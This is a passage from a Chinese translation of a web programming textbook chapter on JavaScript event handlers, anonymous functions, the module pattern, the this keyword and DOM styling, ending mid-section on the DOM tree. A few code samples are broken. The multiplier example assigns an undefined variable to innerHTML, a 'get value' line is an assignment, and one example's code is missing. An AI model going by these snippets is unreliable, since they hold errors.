许多学生在 window.onload 中附加事件处理程序时错误地写上了 ()。这可能是因为我们习惯于使用括号调用函数。但将函数作为事件处理程序附加与调用它不同。我们实际上是指定希望浏览器在事件发生时稍后调用它。无论是在附加 window.onload 处理程序时，还是在其函数内部附加其他处理程序时，都可能犯此错误。示例 9.8 显示了一个错误示例和一个修正后的版本。

```
window.onload = pageLoad(); // incorrect
window.onload = pageLoad; // correct
...
okayButton.onclick = okayClick(); // incorrect
okayButton.onclick = okayClick; // correct
```

## 示例 9.8 常见错误：附加事件处理程序时的括号

如果通过我们网站链接的 JSLint 检查器运行代码，它应该能捕捉此错误并报告错误以帮助您找到它。顺便说一句，另一个常见错误是错误地大写事件属性名称。事件名称全小写，不像大多数变量那样大写。示例 9.9 显示了一个事件的错误大写形式，随后是正确版本。

```
window.onload = pageload; // incorrect
window.onload = pageLoad; // correct
```

## 示例 9.9 常见错误：事件名称大小写不正确

## 9.1.2 匿名函数

有时您希望快速创建一个函数而不必费心给它命名。例如，您作为 `window.onload` 事件处理程序附加的函数是您永远不会再次调用的函数。声明并命名它浪费了几行代码，而在代码的其余部分您也永远不会再通过其名称引用它。对于这种情况，JavaScript 允许您声明匿名函数。*匿名函数* 是指未命名的函数，因此只有在声明时将其存储为变量、附加到事件处理程序等情况下才能调用。创建匿名函数的语法如示例 9.10 所示。

**匿名函数** 未命名的函数；用于快速创建和附加事件处理程序。

```
function(parameters) {
 statements;
 }
```

## 示例 9.10 匿名函数声明的语法模板

通常您会创建一个匿名函数并立即将其作为事件处理程序赋值或作为参数传递。在本教材中，我们使用匿名函数最常见的地方是作为 `window.onload` 处理程序。将匿名函数作为 `window.onload` 处理程序附加的语法如示例 9.11 所示。请注意，您仍应在匿名函数的右花括号后加上分号。

```
window.onload = function() {
 statements;
 };
```

## 示例 9.11 匿名 window.onload 处理程序的语法模板

示例 9.12 修改了我们之前的乘法器代码，以使用匿名 window.onload 处理程序。代码少了几行，省去了为 onload 处理程序函数想名字的麻烦。

```
<!-- <button id="compute">Compute!</button> -->
...
// called when page loads; sets up event handlers
window.onload = function() {
    var computeButton = document.getElementById("compute");
    computeButton.onclick = compute;
};
```

```
// Multiplies two numbers typed into input boxes on the page,
// and displays the result in a span on the page.
function compute() {
    var input1 = document.getElementById("num1"); // fetch the 2 numbers
    var input2 = document.getElementById("num2");
    var answer = input1.value * input2.value; // compute result
    answer.innerHTML = result;
}
```

## 示例 9.12 匿名 window.onload 处理程序

## 模块模式

在大型网站中出现的一个问题是，一个页面可能链接到多个冲突的脚本。当您的 HTML 文件链接到多个脚本文件时，它们会逐个执行。就好像将它们全部粘贴到一个大文件中一样。通常这没问题，但当两个脚本都声明同名的全局变量或函数时，就会出现问题。后一个脚本的定义会替换早先脚本的声明，通常会破坏页面的功能。

一般来说，解决此问题的方法是确保您的脚本不声明任何全局变量或函数，除非绝对必要。实现此目标的一个巧妙技巧是将整个脚本包装在一个函数中，因为函数有自己的作用域。请考虑以下 JavaScript 代码。它声明了三个全局符号：两个变量和一个函数。

```
var a = 42;        // 3 global symbols declared (a, b, f)
var b = "hi";
function f() { alert(a + b); }
```

我们可以通过将所有代码包装在一个函数中然后调用该函数来减少声明的全局符号数量。我们需要声明一个包装函数，将所有原始代码放入包装函数中，最后调用包装函数。

```
function wrapper() {     // 1 global symbol declared (wrapper)
    var a = 42;
    var b = "hi";
    function f() { alert(a + b); }
}
```

```
wrapper();
```

这个包装版本更好，但它仍然定义了一个全局符号：包装函数本身。要完全摆脱全局声明，我们可以将代码包装到一个匿名函数中，然后调用该匿名函数。由于匿名函数没有名称，如果我们想调用我们的



必须在声明匿名函数的同一语句中执行此操作。这样做的语法如示例 9.13 所示。这种技巧称为模块模式。

```
(function() {
 statements;
 })();
```

## 示例 9.13 模块模式的语法模板

请注意此处所有各种圆括号和花括号。函数体仍然由 {} 花括号包围，但整体函数声明还必须包含在额外的一组圆括号中。在这些包围圆括号之后和之外，跟随另一组 () 以表示我们要调用刚刚声明的函数。此语法的字面意思是：“我想声明以下匿名函数，并且现在立即想要调用它。”

将该模式应用于我们之前的示例代码，会产生示例 9.14 中所示的代码

```
(function() {
 // @ global symbols declared (module pattern)
 var a = 42;
 var b = "hi";
 function f() { alert(a + b); }
 })();
```

## 示例 9.14 使用模块模式

如果你编写的代码可能会与其他脚本合并，或将来可能会合并，则使用模块模式被视为良好做法。

### 9.1.3 this 关键字

以非侵入式方式附加事件处理程序还有另一个我们尚未讨论的好处。附加后，事件处理程序会绑定到元素对象。这意味着处理程序函数的代码知道它正在监听哪个元素，并可以在其代码中引用该对象。引用元素对象的关键字是 this。

this
一个引用当前对象的关键字。在事件处理程序中，引用附加了处理程序的元素。

假设我们想要编写一个带有简单小费计算器的页面。用户将输入小计金额，然后单击三个按钮之一以指示 10%、15% 或 18% 的小费。单击按钮后，将计算并显示适当的小费金额。示例 9.15 显示了相关 HTML 代码。

```
<h1>Tip Calculator</h1>

<div>
$<input id="subtotal" type="text" size="5" /> subtotal <br />
<button id="tenpercent">10%</button>
<button id="fifteenpercent">15%</button>
<button id="eighteenpercent">18%</button>
<span id="total"></span>
</div>
```

## 小费计算器

![](img/b9238616310716971170a44e5b96fc70_363_0.png)

## 示例 9.15 小费计算器 HTML 代码

让我们编写代码来仅处理 10% 小费按钮。我们将设置一个 window.onload 处理程序，在单击 tenpercent 按钮时运行。（我们使用稍微简化的语法来做到这一点，调用 document.getElementById 并直接设置返回的 DOM 对象的 .onclick 属性。）示例 9.16 显示了代码。在 computeTip10 事件处理程序函数中，我们从页面获取小计金额并将其解析为实数。然后计算该金额的 10%，并将结果插入到 id 为 total 的 span 中。

```
window.onload = function() {
 document.getElementById("tenpercent").onclick = computeTip10;
};

// Computes proper tip amount based on the subtotal and 10% tip.
function computeTip10() {
 var subtotal = parseFloat(document.getElementById("subtotal").value);
 var tipAmount = subtotal * 10 / 100.0;
 document.getElementById("total").innerHTML = "Tip: $" + tipAmount;
}
```

## 示例 9.16 小费计算器初始 JavaScript 代码

如你所想象，15% 和 18% 小费的代码与 10% 小费的代码几乎相同。我们不想冗余地复制同一份代码三次。

> **常见错误**
> 尝试附加带参数的事件处理程序
> 
> 新学生常常错误地尝试附加带参数的事件处理程序。例如，在这个小费计算器程序中，学生试图编写一个接受小费百分比作为参数的 computeTip 函数，并在附加事件处理程序时调用该函数。示例 9.17 的代码没有正确附加其事件处理程序。

```
// This does not work!
window.onload = function() {
    document.getElementById("tenpercent").onclick
        = computeTip(10);
    document.getElementById("fifteenpercent").onclick
        = computeTip(15);
    document.getElementById("eighteenpercent").onclick
        = computeTip(18);
};
```

## 示例 9.17 常见错误：附加事件处理程序时传递参数

代码无法工作的原因是事件处理程序不能有参数。当你编写 computeTip(10) 时，你并不是将 computeTip 函数作为要稍后执行的事件处理程序来附加。你是在调用 computeTip 函数，无论它返回什么值都会被附加为 onclick 处理程序。该函数不返回任何内容，因此 onclick 处理程序被设置为 undefined。

这不是我们想要的；你可能会收到诸如 "subtotal is not defined" 或 "Tip: $NaN" 之类的错误。这是因为 computeTip 函数在 window.onload 处理程序中立即被调用，而不是在单击按钮时稍后调用。因此，DOM 对象尚未正确设置。

将相同的小费计算行为附加到每个按钮的正确方法是利用 this 关键字。我们可以在所有三个按钮上使用相同的事件处理程序。首先，我们将在 window.onload 处理程序中将相同的 computeTip 函数附加到所有三个按钮：

```
window.onload = function() {
    document.getElementById("tenpercent").onclick = computeTip;
    document.getElementById("fifteenpercent").onclick = computeTip;
    document.getElementById("eighteenpercent").onclick = computeTip;
};
```

当我们将 computeTip 附加到每个按钮时，这使得在 computeTip 的代码内部，我们可以通过 this 关键字引用每次单击的按钮的 DOM 对象。我们可以通过查看按钮中的 innerHTML 来找出来自该按钮的小费金额。innerHTML 文本将是诸如 "10%" 或 "18%" 之类的字符串。如果我们在此字符串上调用 JavaScript 的 parseInt 函数，它将剥离 % 符号并返回相应的整数，例如 10 或 18。示例 9.18 显示了代码。

```
// Computes proper tip amount based on the subtotal and tip percentage.
function computeTip() {
    var subtotal = parseFloat(document.getElementById("subtotal").value);
    var tipPercent = parseInt(this.innerHTML);
    var tipAmount = subtotal * tipPercent / 100.0;
    document.getElementById("total").innerHTML = "Tip: $" + tipAmount;
}
```

## 示例 9.18 改进的小费计算器事件处理程序

现在我们能够重用同一个事件处理程序来监听三个不同的元素，并且对每个被单击的元素都能做正确的事情。

在全局代码或常规函数（未绑定到任何对象或 DOM 元素的函数）中，this 引用指的是整个浏览器窗口，即全局 window 对象。通常，不鼓励引用或向全局对象分配属性。如果你的脚本正在按照前一章所述运行在严格模式下，则未绑定代码上的 this 引用将出于安全考虑指向 null 而不是 window。

在许多元素上共享一个事件处理程序只有在你以非侵入式方式在 JavaScript 代码中附加事件处理程序时才有效。如果你的事件处理程序以 HTML 中的属性形式“侵入式”附加，代码将无法正确绑定，this 关键字也无法按预期工作。在这样的代码中，this 实际上指的是全局 window 对象，这可能不是你想要的。原因很微妙，与将函数绑定到对象的概念有关。像 onclick 属性这样的侵入式处理程序从技术上讲将其代码包装在一个匿名块中，这会干扰我们希望将函数绑定到对象的方式。有关此问题的详细解释，请参阅本章末尾的参考资料部分，查找关于 this 关键字的 Quirksmode 链接。

## 自我检查

- 1. 什么是非侵入式 JavaScript？为什么使用侵入式 JavaScript 是不良风格，为了使 JavaScript 代码变得非侵入式，需要做哪些关键更改？
- 2. 六个全局 JavaScript DOM 对象是什么，每个对象分别代表什么？
- 3. 什么是“用户代理”字符串？为什么在 JavaScript 代码中检查浏览器名称和用户代理字符串，并使用它们的值来控制程序的行为或功能是不良做法？
- 4. 描述必须对上一章案例研究中的 Hangman JavaScript 代码进行哪些特定更改，以使其使用非侵入式 JavaScript。
- 5. 什么是匿名函数，它在 JavaScript 代码中如何有用？
- 6. 假设一个页面有以下 HTML 代码，包含四个代表美式足球得分选项的按钮。单击每个按钮时，相应的分数将添加到玩家的总分中。描述一种为该页面编写 JavaScript 代码的方法，通过使用 this 关键字来避免冗余。

```
<button id="touchdown">6 points (touchdown)</button>
<button id="fieldgoal">3 points (field goal)</button>
<button id="safety">2 points (safety/2-point conversion)</button>
<button id="extrapoint">1 point (extra point)</button>
<input id="total" type="text" value="0" />
```





## 9.2 DOM 元素对象

在之前的示例中，我们已经见过页面元素的 DOM 对象。但我们与这些对象的交互非常有限：我们为 `span` 元素设置了 `innerHTML`，并与文本框的 `value` 进行了交互。这些 DOM 对象实际上包含丰富的其他属性和方法，我们可以在 JavaScript 代码中使用它们。在本节中，我们将探索 DOM 对象的一些基本功能及其交互方式。我们将在下一章中更详细地探讨 DOM 交互。

### 9.2.1 与文本交互

我们在 DOM 对象上想要执行的大部分操作涉及获取、操作和设置文本。元素内部的文本可以作为字符串访问，我们可以使用上一章展示的字符串方法来操作这些字符串。但是，访问元素文本的方式因元素而异，因此值得在此讨论。还有与文本内容相关的一些浏览器不兼容问题。

更改元素内部文本的 ECMAScript 标准方式是设置其 `textContent` 属性。该属性得到所有符合标准的浏览器支持，但不幸的是不被 Internet Explorer 支持，后者使用名为 `innerText` 的非标准属性。由于这个丑陋的不兼容性，迄今为止在本教材中，我们改用 `innerHTML` 属性来设置文本。尽管 `innerHTML` 目前不是 ECMAScript 标准的一部分，但它将包含在下一版 ECMAScript 标准中，并且已得到所有主流浏览器的支持。这些属性在表 9.9 中进行了总结。

| 属性名称 | 描述 | 支持 |
|---|---|---|
| innerHTML | 节点内的文本和/或 HTML 标签 | 所有浏览器（非标准） |
| innerText | 节点内的文本（不含 HTML 标签） | 仅 IE |
| textContent | 节点内的文本（不含 HTML 标签） | 除 IE 之外的所有浏览器 |
| value | 表单控件内的文本值 | 所有浏览器 |

表 9.9 用于获取文本/HTML 内容的各种 DOM 属性

例如，要将 id 为 `error` 的段落设置为显示特定的错误消息，你可以编写以下代码，该代码适用于符合标准的浏览器：

```
var errorArea = document.getElementById("error");
errorArea.textContent = "Error: Missing last name";
```

如果你希望代码在包括 Internet Explorer 在内的所有浏览器上工作，你可以编写：

```
// more cross-browser compatible
var errorArea = document.getElementById("error");
errorArea.innerText = errorArea.textContent = "Error: Missing last name";
```

我们觉得双重赋值很麻烦，因此改用 `innerHTML` 属性来设置文本。从技术上讲，设置 `textContent` 在风格上更正确，但浏览器兼容性问题使其对我们来说过于繁琐。

```
// also cross-browser compatible
var errorArea = document.getElementById("error");
errorArea.innerHTML = "Error: Missing last name";
```

innerHTML 属性的一个有趣特性是，它不仅可以用于获取/设置文本内容，还可以用于向页面添加新的 HTML 元素和标签。这种能力非常强大，但可能被滥用，并且通常会导致糟糕的代码。示例 9.19 演示了使用 innerHTML 向页面添加标签。我们强烈不推荐这种风格；我们将在本章后面展示一种更好的风格，即使用名为 document.createElement 的方法向页面添加新元素。

```
// bad code (don't insert HTML tags using innerHTML!)
var div = document.getElementById("mainarea");
div.innerHTML = "<a href=\"foo/bar.html\">Check it out!</a>";
```

### 示例 9.19 滥用 innerHTML

### 示例程序：Shuffler

我们已经看到，要获取和设置大多数普通元素的文本，可以使用前面的属性，例如 innerHTML。如果相关元素是表单控件，例如输入文本框或 textarea，我们则使用 value 属性来访问文本。你也可以通过给 value 赋予一个新字符串，来设置元素中显示的新文本。

假设我们想编写一个页面，让用户在 textarea 中输入多行内容，下方有一个 Shuffle 按钮，点击时会随机重新排列这些行的顺序。示例 9.20 显示了相关的 HTML 代码及其在浏览器中的外观。

```
<h1>Ye Olde Shuffle Tool</h1>
<div>
Items (one per line): <br />
<textarea id="items" rows="10" cols="80"></textarea>
<button id="shuffle">Shuffle It!</button>
</div>
```

古老的洗牌工具

项目（每行一个）

![](img/b9238616310716971170a44e5b96fc70_367_0.png)

### 示例 9.20 Shuffler HTML 代码

这个程序中最棘手的部分可能是数组的实际洗牌算法。由于它既困难，在其他程序中也可能很有用，因此让我们编写一个名为 shuffle 的函数，它接受一个数组作为参数并洗牌该数组的元素。将洗牌算法与 DOM 和事件代码分开，将有助于我们保持代码更整洁并避免错误。

一种简单的洗牌算法是遍历数组的元素，为每个元素选择一个新的随机索引，并将其交换到该索引。为了确保算法相当平衡（即每种元素排列的可能性相同），我们必须确保选择的随机索引大于或等于元素的当前位置。（证明我们的算法是平衡的超出了本教材的范围。）示例 9.21 显示了代码。

```
// Randomly rearranges the elements of the given array.
function shuffle(a) {
    for (var i = 0; i < a.length; i++) {
        // Pick a random index j such that i <= j < a.length - 1
        var j = i + parseInt(Math.random() * (a.length - i));
        // swap the element to that index
        var temp = a[i];
        a[i] = a[j];
        a[j] = temp;
    }
}
```

### 示例 9.21 数组洗牌代码

要让像这样的棘手函数立即正常工作可能很困难。我们建议将 shuffle 函数输入到你的 .js 文件中，然后在 Firefox 中打开页面并弹出 Firebug 控制台。然后声明一个或两个短数组，并在这些数组上调用 shuffle 函数。检查结果以确保它们看起来足够随机。一旦我们确信函数工作正常，就继续编写其余代码。图 9.1 演示了这种技术。

![](img/b9238616310716971170a44e5b96fc70_368_0.png)

### 图 9.1 在 Firebug 控制台中测试 shuffle 函数

现在我们的洗牌算法已实现，可以编写其余代码来附加事件处理程序。当点击 Shuffle 按钮时，我们将从 items 文本区域获取文本，使用其 split 方法将其拆分为行数组，然后在这行数组上调用 shuffle 函数。示例 9.22 显示了代码。

```
window.onload = function() {
    document.getElementById("shuffle").onclick = shuffleClick;
};

function shuffleClick() {
    var items = document.getElementById("items");
    var lines = items.value.split("\n"); // split into lines
    shuffle(lines);
    items.value = lines.join("\n"); // put back into text area
}
```

### 示例 9.22 Shuffler JavaScript 代码

## 9.2.2 调整样式

DOM 可用于修改页面元素的样式和屏幕外观。这是通过 DOM 对象的 style 属性完成的。该属性代表 HTML 元素的 style 特性，并直接连接到该元素的 CSS。style 属性不是字符串，而是一个对象，包含几十个属性，每个属性对应该元素可能的 CSS 属性之一。访问这些属性的语法在示例 9.23 中显示。

```
element.style.property = value; // get value
element.style.property = value; // set value
```

### 示例 9.23 DOM style 属性

对于大多数 CSS 属性，都有一个同名的对应 DOM style 对象属性。例如，假设你的页面中有以下 HTML 代码：

```
<p id="slogan">Eat at Joe's. You can't beat our prices!</p>
```

要将上述段落的文本颜色设置为红色，你可以使用以下 JavaScript 代码：

```
var paragraph = document.getElementById("slogan");
paragraph.style.color = "red";
```

DOM style 属性的名称尽可能与其 CSS 对应属性相似，但有一些小的差异。DOM style 属性中不能包含连字符，因为 - 是 JavaScript 中的减法运算符。在原本会有连字符的地方，DOM 属性名称会将下一个字母大写。例如，CSS 的 background-color 属性在 DOM 中称为 backgroundColor。

表 9.10 列出了 CSS 属性名称与 DOM 属性名称之间映射的几个示例。这显然是一个不完整的列表，因为这里要列出的样式属性太多了。但是本章的参考资料部分指向 W3Schools 网站上的一个页面，其中列出了所有样式属性的完整列表。DOM style 属性的所有值都存储为字符串，如果未设置属性，则值为空字符串 ""。

| CSS 属性名称 | DOM 属性名称 | 示例 |
|---|---|---|
| background-color | backgroundColor | "#ff00dd" |
| border | border | "1em solid red" |
| border-top-width | borderTopWidth | "3px" |
| color | color | "red" |
| float | cssFloat | "left" |
| font-weight | fontWeight | "bold" |
| font-size | fontSize | "12pt" |
| z-index | zIndex | "456" |

表 9.10 DOM style 属性名称

DOM 对象的 style 属性对于设置新样式很有用，但在尝试检查 CSS 中定义的预存在元素样式时存在一些问题，我们将在后面的章节中探讨。在下一章中，我们将学习一种绕过此限制的方法。





## 示例程序：永不放弃你

你可能熟悉流行的网络恶作剧“瑞克骗局”（Rick rolling），其中一个人骗另一个人观看瑞克·阿斯利（Rick Astley）1987年的热门歌曲《永不放弃你》（"Never Gonna Give You Up"）的视频。让我们编写一个简短页面，显示该歌曲的歌词，并在歌词下方放置一些控件。这些控件将使用户能够更改歌词的字体系列和样式。图 9.2 显示了所需的页面外观。

![](img/b9238616310716971170a44e5b96fc70_370_0.png)

### 图 9.2 所需的瑞克·阿斯利页面外观

让我们先编写此页面的 HTML 代码。歌词本身只是一个带有换行的段落。我们将为其指定 id 为 lyrics，因为我们稍后将使用 DOM 访问此段落。歌词下方有两个带控件的 div。第一个 div 有三个用于字体系列的单选按钮。回顾一下，为了确保同一时间只能选中一个单选按钮，我们必须通过给这三个按钮都赋予相同值的 name 属性来对它们进行分组。字体单选按钮下方有两个用于粗体和斜体样式的复选框。将它们设为复选框比单选按钮更合理，因为一种字体既可以是粗体又可以是斜体，也可以只选其中一种，或者两者都不选。我们还将把每个单选按钮和复选框及其文本包裹在 label 中，以便其文本可点击。示例 9.24 显示了 HTML 代码。

```html
<p id="lyrics">
Never gonna give you up <br /> Never gonna let you down <br />
Never gonna run around and desert you <br />
Never gonna make you cry <br /> Never gonna say goodbye <br />
Never gonna tell a lie and hurt you
</p>
<div>
Font:
<label><input id="serif" type="radio" name="font" checked="checked" />
Serif</label>
<label><input id="fantasy" type="radio" name="font" />
Fantasy</label>
<label><input id="monospace" type="radio" name="font" />
Monospace</label>
</div>
<div>
Style:
<label><input id="bold" type="checkbox" /> Bold</label>
<label><input id="italic" type="checkbox" /> Italic</label>
</div>
```

### 示例 9.24 瑞克·阿斯利 HTML 代码

现在让我们编写 JavaScript 代码来为控件添加行为。让我们先从粗体和斜体复选框开始。我们需要为每个复选框添加 onclick 处理程序，因此将设置一个 window.onload 处理程序来附加这些处理程序。boldClick 和 italicClick 函数尚未编写：

```javascript
window.onload = function() {
    document.getElementById("bold").onclick = boldClick;
    document.getElementById("italic").onclick = italicClick;
};
```

示例 9.25 展示了对 boldClick 函数的初步尝试。回顾一下，font-weight 是控制粗细的 CSS 属性。因此，要使字体加粗，我们访问歌词段落的 DOM 对象，并将其 style 属性的 fontWeight 设置为字符串 "bold"。

### 示例 9.25 有缺陷的 boldClick 函数

我们最初的 boldClick 函数的问题是，无论用户是否取消勾选复选框，它都会始终将文本设为粗体。我们的代码实际上应该检查复选框是否被选中，如果选中则将字体粗细设为 bold，否则设为 normal。回顾一下，被点击的复选框可以通过 this 引用自身。斜体复选框应遵循类似模式，但斜体使用的 CSS 属性是 font-style，对应 DOM 中的 fontStyle 属性。示例 9.26 显示了修正后的代码，现在附加到页面后可正常工作。

```javascript
// Called when the Bold checkbox is clicked.
function boldClick() {
    var lyrics = document.getElementById("lyrics");
    if (this.checked) {
        lyrics.style.fontWeight = "bold";
    } else {
        lyrics.style.fontWeight = "normal";
    }
}

// Called when the Italic checkbox is clicked.
function italicClick() {
    var lyrics = document.getElementById("lyrics");
    if (this.checked) {
        lyrics.style.fontStyle = "italic";
    } else {
        lyrics.style.fontStyle = "normal";
    }
}
```

### 示例 9.26 设置字体粗细和样式的 JavaScript 代码

现在是时候编写更改歌曲歌词所用字体的代码了。每个单选按钮都需要 onclick 处理程序，因此我们将在 window.onload 函数中附加它们。回顾一下，要设置 Serif 或 Monospace 之类的字体，必须更改段落的 CSS font-family 属性，这对应于其 DOM 对象的 fontFamily 属性。例如，如果点击了 monospace 单选按钮，我们必须将段落的 fontFamily 设置为 "monospace"。

你可能认为这里需要 3 个函数，每个单选按钮一个。但在这种情况下，我们可以使用一个巧妙的技巧来避免冗余。我们想要的 fontFamily 值与被点击的单选按钮的 id 相同。（我们故意选择那些 id 值，是为了让以后编写 JavaScript 代码更加容易，这是一个好技巧。）单选按钮可以在事件处理程序中通过 this 引用自身。因此，我们可以获取 this.id 并将字体系列设置为该值。示例 9.27 显示了修改后的 JavaScript 代码以及点击一些按钮后在浏览器中呈现的外观。

```javascript
window.onload = function() {
    document.getElementById("serif").onclick = fontClick;
    document.getElementById("fantasy").onclick = fontClick;
    document.getElementById("monospace").onclick = fontClick;
    document.getElementById("bold").onclick = boldClick;
    document.getElementById("italic").onclick = italicClick;
};
```

```javascript
// Called when one of the font radio button is clicked.
function fontClick() {
    var lyrics = document.getElementById("lyrics");
    lyrics.style.fontFamily = this.id;
}
```

- 永不放弃你
- 永不让你失望
- 永不四处奔波并抛弃你
- 永不让你哭泣
- 永不说再见
- 永不撒谎并伤害你

字体：○ Serif ○ Fantasy ○ Monospace
样式：[x] 粗体 [x] 斜体

### 示例 9.27 设置字体系列的 JavaScript 代码

让我们为页面添加最后一个功能，以说明使用 DOM 进行样式设置时的几个陷阱。让我们实现这样一个效果：每次更改字体系列时，字体大小都会变大。起初，我们只需尝试在更改字体时将大小设置为 20pt。回顾一下，歌词的字体大小由 CSS font-size 属性表示，这对应于 DOM 中的 fontSize 属性。示例 9.28 展示了增大字体大小的错误初步尝试。

```javascript
// Called when one of the font radio button is clicked.
function fontClick() {
    var lyrics = document.getElementById("lyrics");
    lyrics.style.fontFamily = this.id;
    lyrics.style.fontSize = 20; // does not work!
}
```

![](img/b9238616310716971170a44e5b96fc70_372_0.png)

### 示例 9.28 增大字体大小的失败尝试

我们代码中的错误在于 fontSize 属性不是像 20 这样的整数。相反，它必须是一个带有单位的字符串，例如 px、pt、em 等。正确的代码行如下：

```javascript
lyrics.style.fontSize = "20pt";
```

让我们稍微修改此功能，以演示 DOM 样式设置中的另一个常见陷阱。假设我们不想每次都将字体大小设置为 20pt，而是希望每次更改字体系列时将字体大小增大 2pt。以下代码是为此目的的失败尝试：

```javascript
lyrics.style.fontSize += 2;
```

同样，我们要记住不能只是在像 "12pt" 这样的字符串上加 2 就得到像 "14pt" 这样的新字符串。以下代码也无法正常工作：

```javascript
lyrics.style.fontSize += "2pt";
```

增大字体大小的正确做法是先通过对旧的 fontSize 值调用 parseInt 来获取其旧大小值的整数。然后将此整数增加 2，并将这个新的更大值设置为段落的字体大小，确保附加后缀 "pt"。以下代码是一个改进：

```javascript
var oldSize = parseInt(lyrics.style.fontSize); // e.g. 12
lyrics.style.fontSize = (oldSize + 2) + "pt"; // e.g. "14pt"
```

但信不信由你，这段代码仍然无法工作。问题在于 fontSize 属性只有在页面的 HTML、JavaScript 或 CSS 代码显式为该元素设置了字体大小时才会有值。页面首次加载时，我们的歌词段落元素没有显式设置的字体大小——它最初依赖于浏览器对段落的默认字体大小。因此，第一次点击字体单选按钮时，lyrics.style.fontSize 的值为 ""（空字符串），当我们对空字符串调用 parseInt 时，结果为 NaN。目前，我们解决此问题的权宜之计是使用 || 运算符，如果未指定则默认字体大小为 12。一旦在我们的 JavaScript 中通过 DOM 显式使用 fontSize，每次选择字体时字体都将按预期增大 2pt。在下一章中，我们将看到一种更好的方法来查找页面内容的样式信息，即使 HTML 或 CSS 中未显式设置。

```javascript
// Called when one of the font radio button is clicked.
function fontclick() {
    var lyrics = document.getElementById("lyrics");
    lyrics.style.fontFamily = this.id;

    // enlarge font size by 2pt
    var oldSize = parseInt(lyrics.style.fontSize) || 12; // default 12
    lyrics.style.fontSize = (oldSize + 2) + "pt";
}
```

- 永不放弃你
- 永不让你失望
- 永不四处奔波并抛弃你
- 永不让你哭泣
- 永不说再见
- 永不撒谎并伤害你

![](img/b9238616310716971170a44e5b96fc70_373_0.png)





## 9.2.3 不显眼的样式

我们已经讨论了不显眼的 JavaScript 作为改善内容与代码分离的一种方式。但还有一个更微妙的分离我们也应该讨论：即 JavaScript 代码与样式/呈现之间的分离。

迄今为止，我们的 JavaScript 代码中有大量直接修改元素 CSS 样式属性的语句。这实际上是一种糟糕的风格（无意双关），因为我们将样式、字体、颜色等硬编码到了 JavaScript 代码中。假设我们的代码使得每次点击按钮时，该按钮的文本都会变红，如示例 9.30 所示。

```
// called when a button is clicked on the page
function buttonClick() {
this.style.color = "red"; // set the button's text to a red color
}
```

### 示例 9.30 重新设置按钮样式的 JavaScript 代码（糟糕的风格）

如果我们后来决定重新设计网站，改变网站的外观，希望按钮是绿色而不是红色，那怎么办？我们不仅要修改 CSS 文件，还要修改 JavaScript 代码。理想情况下，我们应该只需更改 CSS 文件来改变网站的呈现，而不需要动 JavaScript 中的任何内容。

编写良好的 JavaScript 代码应尽可能少地包含 CSS 样式代码。只要可能，你就应该使用 JavaScript 来修改元素上的类和/或 ID，然后在 CSS 文件中定义这些类和 ID 的外观。DOM 元素对象包含名为 className 和 id 的属性来帮助我们。示例 9.31 演示了这一想法。

```
/* CSS style for buttons that have been clicked. */
.clickedbutton {
color: red;
}
// called when a button is clicked on the page
function buttonClick() {
this.className = "clickedbutton";
}
```

### 示例 9.31 使用 DOM 设置 CSS 类

className 属性有点笨拙，因为它只是一个字符串。如果按钮已经有一个预先存在的类，我们设置 className 的代码就会将其覆盖并替换为 clickedbutton 类；这样很难添加和删除多个类。HTML5 的 DOM 增加了一种使用 DOM 优雅处理同一元素上多个类的方法。有一个名为 classList 的新属性，它将元素上的所有类表示为类似数组的集合。表 9.11 显示了它的所有方法。访问此属性的语法如示例 9.32 所示：

```
element.classList.methodName("class")
```

### 示例 9.32 访问 classList 属性的语法模板

| 方法名 | 描述 |
|---|---|
| add(class) | 将给定的 CSS 类字符串应用到元素的类集合中 |
| contains(class) | 如果给定的类应用于此元素，则返回 true |
| remove(class) | 从此元素中移除给定的 CSS 类 |
| toggle(class) | 如果当前已应用该类，则将其移除；否则将其应用 |

**表 9.11 DOM 元素的 classList 属性的方法**

例如，如果前面示例中被点击的按钮在其 class 属性中还有其他类，而你不想破坏这些类，你可以编写示例 9.33 所示的代码。请注意，这是 HTML5 中的新属性，旧版浏览器不支持。

```
function buttonClick() {
    this.classList.add("clickedbutton");
}
```

### 示例 9.33 使用 classList 属性

你也可以使用类似数组的语法访问每个类，例如 element.classList[0] 和 element.classList.length。

### 自我检查

- 7. textContent、innerText、innerHTML 和 value 属性之间有什么区别？每个属性应该在什么情况下使用？
- 8. 如何使用 DOM 更改元素的背景颜色？你会与哪个对象（或哪些对象）交互，样式属性名称是什么？你会访问哪个属性来使元素向左浮动？
- 9. 写一行代码，将存储在名为 myBox 的变量中的元素的宽度更改为 500 像素。
- 10. 如何使用 DOM 更改应用于给定元素的 CSS 类（或类）？
- 11. 什么是不显眼的样式，为什么它有益？
- 12. 之前的一个问题要求你将元素的宽度更改为 500 像素。修改此代码以使用不显眼的样式：假设我们将宽度设置为 500 像素的原因是我们的页面上有信息框，并且我们希望所有信息框的宽度都为 500 像素。创建适当的 CSS 样式内容来实现这一点。

## 9.3 DOM 树

在本节中，我们将讨论在 JavaScript 代码中遍历和访问 DOM 对象的方法。我们将学习相关 DOM 对象之间的连接，如何在代码中使用循环检查元素组，以及如何动态地从页面中添加和删除元素。

如前一章所讨论，JavaScript 将页面上的每个元素表示为一个对象。这些对象以树状结构相互连接，它们之间有父、子和兄弟链接，有时被称为页面的 DOM 树。页面的 DOM 树结构反映了页面 HTML 内容的结构。例如，如果一个 div 节包含一个带有三个 li 项的 ul 列表，则表示 ul 的 JavaScript 对象将引用 div 作为其父级，并引用 li 项作为其子级。li 项引用其他 li 作为兄弟，并引用 ul 作为其父级。

DOM 对象有时也被称为 DOM 节点，因为它们就像链表或树数据结构中的节点。每个节点都有对其父级（包含它的元素）、其兄弟（具有相同父级的其他元素）和其子级（包含在其中的元素）的引用。图 9.3 显示了一个简短的网页及其生成的 DOM 树图（仅元素）。

```
<!DOCTYPE html>
<html>
<head>
<title>Page Title</title>
<meta name="description" content="A really great web site" />
</head>

<body>
<h1>This is a heading</h1>
<p>A paragraph with a <a href="http://www.google.com/">link</a>.</p>
<ul>
<li>a list item</li>
<li>another list item</li>
<li>a third list item</li>
</ul>
</body>
</html>
```

![](img/b9238616310716971170a44e5b96fc70_376_0.png)

图 9.3 一个基本网页及其生成的 DOM 树

## 9.3.1 DOM 节点

页面上可能出现的不同类型内容有三种节点：

- 元素节点表示 HTML 标签。它可以有子节点和/或属性。
- 文本节点表示块级元素内的内联文本。它始终作为元素节点的子节点出现。它不能有子节点或属性。
- 属性节点表示元素开始标签内的属性名/值对。它与元素相关，但不被视为该节点的子节点。属性节点不能有任何子节点或属性。

考虑下面图 9.4 中所示的简短 HTML 代码片段。其 HTML 将被表示为代码下方所示的 DOM 树。

```
